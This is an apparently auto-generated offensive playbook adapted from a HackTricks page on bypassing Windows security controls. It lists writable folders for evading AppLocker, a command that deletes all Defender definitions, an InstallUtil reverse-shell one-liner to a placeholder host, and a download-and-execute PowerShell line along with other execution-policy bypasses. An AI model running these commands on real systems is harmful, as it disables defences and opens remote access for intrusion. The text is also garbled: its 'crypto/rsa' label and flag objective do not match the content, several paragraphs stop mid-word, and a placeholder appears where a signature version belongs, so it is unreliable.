# Windows Security Controls

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A7AF1FE005A6AB1B`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/authentication-credentials-uac-and-efs/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/authentication-credentials-uac-and-efs/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

An application whitelist is a list of approved software applications or executables that are allowed to be present and run on a system. The goal is to protect the environment from harmful malware and unapproved software that does not align with the specific business needs of an organization. AppLocker is Microsoft's application whitelisting solution and gives system administrators control over which applications and files users can run. It provides granular control over executables, scripts, Windows installer files, DLLs, packaged apps, and packed app installers.\ It is common for organizations to block cmd.exe and PowerShell.exe and write access to certain directories, but this can all be b

## Concept

An application whitelist is a list of approved software applications or executables that are allowed to be present and run on a system. The goal is to protect the environment from harmful malware and unapproved software that does not align with the specific business needs of an organization. AppLocker is Microsoft's application whitelisting solution and gives system administrators control over which applications and files users can run. It provides granular control over executables, scripts, Windows installer files, DLLs, packaged apps, and packed app installers.\ It is common for organizations to block cmd.exe and PowerShell.exe and write access to certain directories, but this can all be b

## Objective

Reproduce the documented solution for Windows Security Controls and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bypass
- Check
- Group Managed Service Accounts (gMSA)
- Reverse shell:

## Tools

file

## Phases

### exploitation: Bypass

Useful Writable folders to bypass AppLocker Policy: If AppLocker is allowing to execute anything inside C:\Windows\System32 or C:\Windows there are writable folders you can use to bypass this. Commonly trusted "LOLBAS's" binaries can be also useful to bypass AppLocker. Poorly written rules could also be bypassed For example, , you can create a folder called allowed anywhere and it will be allowed. Organizations also often focus on blocking the %System32%\WindowsPowerShell\v1.0\powershell.exe exe

Documented artifact:
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing

### analysis: Check

To check the status of Defender you can execute the PS cmdlet Get-MpComputerStatus (check the value of RealTimeProtectionEnabled to know if it's active): PS C:\> Get-MpComputerStatus [...] AntispywareEnabled : True AntispywareSignatureAge : 1 AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM AntispywareSignatureVersion : {target_ip} AntivirusEnabled : True [...] NISEnabled : False NISEngineVersion : 0.0.0.0 [...] RealTimeProtectionEnabled : True RealTimeScanDirection : 0 PSComputerName : T

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

### analysis: Group Managed Service Accounts (gMSA)

Microsoft developed Group Managed Service Accounts (gMSA) to simplify the management of service accounts in IT infrastructures. Unlike traditional service accounts that often have the "Password never expire" setting enabled, gMSAs offer a more secure and manageable solution: Automatic Password Management: gMSAs use a complex, 240-character password that automatically changes according to domain or computer policy. This process is handled by Microsoft's Key Distribution Service (KDC), eliminating

```bash
/GMSAPasswordReader --AccountName jkohler
```

### exploitation: Reverse shell:

You can use ReflectivePick or SharpPick to execute Powershell code in any process and bypass the constrained mode. For more info check: https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode.

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost={target_ip} /rport=443 /U c:\temp\psby.exe
```

### analysis: PS Execution Policy

By default it is set to restricted. Main ways to bypass this policy: More can be found here

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/authentication-credentials-uac-and-efs/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/authentication-credentials-uac-and-efs/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
